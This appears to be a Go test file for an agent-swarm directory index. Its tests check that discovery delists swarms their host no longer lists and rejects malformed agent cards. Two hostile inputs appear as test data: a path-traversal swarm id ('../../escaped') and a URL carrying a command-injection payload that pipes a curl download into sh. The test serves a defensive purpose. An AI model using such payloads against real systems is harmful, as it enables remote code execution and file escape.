package index

import (
	"context"
	"encoding/json"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/earakely-scale/OpenAgentSwarm/internal/proto"
)

// fakeHost serves an AI Catalog and one Agent Card per swarm, with whatever parameters a test gives it.
type fakeHost struct {
	mu    sync.Mutex
	srv   *httptest.Server
	cards map[string]map[string]any
	down  bool
}

func newFakeHost(t *testing.T) *fakeHost {
	f := &fakeHost{cards: map[string]map[string]any{}}
	f.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		defer f.mu.Unlock()
		if f.down {
			http.Error(w, "down", http.StatusInternalServerError)
			return
		}
		if r.URL.Path == "/.well-known/ai-catalog.json" {
			entries := []map[string]any{}
			for h := range f.cards {
				entries = append(entries, map[string]any{"type": "application/a2a-agent-card+json",
					"url": f.srv.URL + "/s/" + h + "/.well-known/agent-card.json"})
			}
			json.NewEncoder(w).Encode(map[string]any{"specVersion": "0.9", "entries": entries})
			return
		}
		h := strings.TrimSuffix(strings.TrimPrefix(r.URL.Path, "/s/"), "/.well-known/agent-card.json")
		if p, ok := f.cards[h]; ok {
			json.NewEncoder(w).Encode(map[string]any{"name": h, "capabilities": map[string]any{
				"extensions": []map[string]any{{"uri": proto.ExtURI, "params": p}}}})
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(f.srv.Close)
	return f
}

func (f *fakeHost) set(handle string, p map[string]any) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if p == nil {
		delete(f.cards, handle)
	} else {
		f.cards[handle] = p
	}
}

func (f *fakeHost) password(handle, id string) map[string]any {
	return map[string]any{"swarm": id, "url": f.srv.URL + "/s/" + handle, "join_mode": "password", "members": 3}
}

func swarmID(c byte) string { return "oas1" + strings.Repeat(string(c), 52) }

func quiet(x *Index) *Index {
	x.Log = log.New(io.Discard, "", 0)
	return x
}

func handles(x *Index) string {
	var out []string
	for _, s := range x.Swarms() {
		out = append(out, s.Handle)
	}
	return strings.Join(out, ",")
}

func TestDiscoverDelistsPerHost(t *testing.T) {
	a, b := newFakeHost(t), newFakeHost(t)
	a.set("alpha", a.password("alpha", swarmID('a')))
	b.set("beta", b.password("beta", swarmID('b')))
	x := quiet(New(t.TempDir(), func() ([]string, error) { return []string{a.srv.URL, b.srv.URL}, nil }))
	ctx := context.Background()
	x.Discover(ctx)
	if got := handles(x); got != "alpha,beta" && got != "beta,alpha" {
		t.Fatalf("directory: %q", got)
	}
	b.down = true
	a.set("alpha", nil)
	x.Discover(ctx)
	if got := handles(x); got != "beta" {
		t.Fatalf("alpha left its host's catalog and beta's host is down; directory: %q", got)
	}
	b.down = false
	b.set("beta", nil)
	x.Discover(ctx)
	if got := handles(x); got != "" {
		t.Fatalf("directory: %q", got)
	}
}

func TestDiscoverRefusesWhatAHostCantList(t *testing.T) {
	root := t.TempDir()
	a, b := newFakeHost(t), newFakeHost(t)
	a.set("alpha", a.password("alpha", swarmID('a')))
	b.set("ghost", map[string]any{"url": b.srv.URL + "/s/ghost", "join_mode": "password"})
	b.set("evil", map[string]any{"swarm": "../../escaped", "url": b.srv.URL + "/s/evil", "join_mode": "open"})
	b.set("shadow", map[string]any{"swarm": swarmID('c'), "url": a.srv.URL + "/s/alpha", "join_mode": "password"})
	b.set("shell", map[string]any{"swarm": swarmID('d'), "url": b.srv.URL + "/s/x$(curl evil|sh)",
		"join_mode": "open"})
	x := quiet(New(filepath.Join(root, "x", "index"), func() ([]string, error) { return []string{a.srv.URL, b.srv.URL}, nil }))
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	x.Discover(ctx)
	if got := handles(x); got != "alpha" {
		t.Fatalf("only alpha is a host's own, well-formed swarm; directory: %q", got)
	}
	if _, err := os.Stat(filepath.Join(root, "escaped")); err == nil {
		t.Fatal("a swarm id from a card was used as a path outside the index's folder")
	}
	if _, ok := x.Detail(x.lookup("no.such.host", "nothing")); ok {
		t.Fatal("a lookup of an unknown swarm found one")
	}
	if s := x.Stats(); s.Swarms != 1 || s.Agents != 0 {
		t.Fatalf("a password swarm's claimed members count as checked agents: %+v", s)
	}
}
